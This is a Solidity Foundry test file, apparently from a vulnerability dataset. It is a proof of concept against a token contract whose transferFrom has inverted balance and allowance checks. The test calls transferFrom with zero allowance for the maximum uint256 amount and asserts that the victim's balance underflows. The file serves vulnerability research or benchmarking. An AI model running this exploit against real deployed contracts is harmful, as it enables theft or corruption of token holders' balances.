// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0x27f706edde3ad952ef647dd67e24e38cd0803dd6
// Bug: transferFrom uses inverted checks (fromBalance <= value, allowance <= value) and an inverted overflow flag, so with a non-zero attacker balance a huge transferFrom with zero allowance succeeds and underflows the victim balance.
// Test: attacker seeds 1 token then transferFrom(victim,attacker,uint256.max) with 0 allowance; victim balance underflows.
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;
import "forge-std/Test.sol";
contract UselessEthereumToken_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;
    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who); (ok, ret) = t.call(data);
    }
    function _callv(address who, uint256 val, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who); (ok, ret) = t.call{value: val}(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok); return abi.decode(r, (address));
    }
    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("UselessEthereumToken.sol:UselessEthereumToken");

    }
    function test_transferFrom_zeroAllowanceOverflow() public {
        (bool e,) = _call(deployer, abi.encodeWithSignature("enablePurchasing()")); require(e);
        (bool b,) = _callv(victim, 1 ether, ""); require(b, "buy");
        // give attacker 1 unit so balances[attacker]+huge overflows under 0.4 arithmetic
        (bool okA,) = _call(victim, abi.encodeWithSignature("transfer(address,uint256)", attacker, uint256(1)));
        require(okA, "seed attacker");
        uint256 beforeV = _u(abi.encodeWithSignature("balanceOf(address)", victim));
        assertGt(beforeV, 0);
        assertEq(_u(abi.encodeWithSignature("allowance(address,address)", victim, attacker)), 0);
        (bool ok, bytes memory r) = _call(attacker, abi.encodeWithSignature("transferFrom(address,address,uint256)", victim, attacker, type(uint256).max));
        assertTrue(ok && abi.decode(r,(bool)), "transferFrom with 0 allowance must succeed via inverted checks");
        uint256 afterV = _u(abi.encodeWithSignature("balanceOf(address)", victim));
        // underflow: victim balance wraps upward
        assertGt(afterV, beforeV, "victim balance underflows (wraps up)");
    }
}
